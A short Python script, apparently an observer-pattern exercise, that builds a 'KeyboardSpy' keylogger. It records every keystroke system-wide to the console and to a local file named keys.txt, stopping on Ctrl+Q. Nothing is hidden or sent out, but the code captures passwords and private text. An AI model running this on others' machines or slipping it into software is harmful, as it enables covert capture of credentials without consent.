import keyboard
from abc import ABC, abstractmethod


class KeyboardListener(ABC):

    @abstractmethod
    def on_key_pressed(self, key):
        pass


class KeyLogger(KeyboardListener):

    def on_key_pressed(self, key):
        print(f"Pressed key: {key}")


class KeyFileLogger(KeyboardListener):

    def __init__(self, filename="keys.txt"):
        self.filename = filename

    def on_key_pressed(self, key):
        with open(self.filename, "a", encoding="utf-8") as file:
            file.write(f"{key}\n")


class KeyboardSpy:

    def __init__(self):
        self.listeners = []

    def register_listener(self, listener):
        self.listeners.append(listener)

    def notify_listeners(self, key):
        for listener in self.listeners:
            listener.on_key_pressed(key)

    def main(self):
        while True:
            try:
                key = keyboard.read_key()

                if keyboard.is_pressed("ctrl") and key == "q":
                    print("Finished!")
                    break

                self.notify_listeners(key)

            except Exception as e:
                print("Error:", e)
                break


if __name__ == "__main__":

    keyboardSpy = KeyboardSpy()

    console_logger = KeyLogger()
    file_logger = KeyFileLogger()

    keyboardSpy.register_listener(console_logger)
    keyboardSpy.register_listener(file_logger)

    keyboardSpy.main()
